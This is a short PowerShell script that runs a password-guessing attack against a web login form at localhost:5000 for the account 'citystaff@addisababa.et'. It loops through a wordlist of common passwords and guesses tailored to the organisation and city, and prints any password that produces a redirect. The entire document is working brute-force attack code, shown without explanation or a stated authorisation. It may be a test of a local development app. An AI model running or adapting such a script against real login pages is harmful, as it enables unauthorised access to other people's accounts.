$pwList = @("123456", "12345678", "password", "Password123!", "Yeka@1234", "admin123", "citystaff", "citystaff123", "CityStaff@123", "CityStaff@2026", "Addis@123", "Addis@2026", "secret", "root", "admin")

foreach ($pw in $pwList) {
    $sess = New-Object Microsoft.PowerShell.Commands.WebRequestSession
    try {
        $res = Invoke-WebRequest -Uri "http://localhost:5000/Login" -Method POST -Body @{ Email="citystaff@addisababa.et"; Password=$pw } -WebSession $sess -MaximumRedirection 0 -UseBasicParsing -ErrorAction SilentlyContinue
        if ($res.StatusCode -eq 302) {
            Write-Host "FOUND PASSWORD: '$pw' -> Redirect: $($res.Headers.Location)" -ForegroundColor Green
            break
        }
    } catch {
        if ($_.Exception.Response -and $_.Exception.Response.StatusCode.value__ -eq 302) {
            Write-Host "FOUND PASSWORD: '$pw' -> Redirect: $($_.Exception.Response.Headers['Location'])" -ForegroundColor Green
            break
        }
    }
}
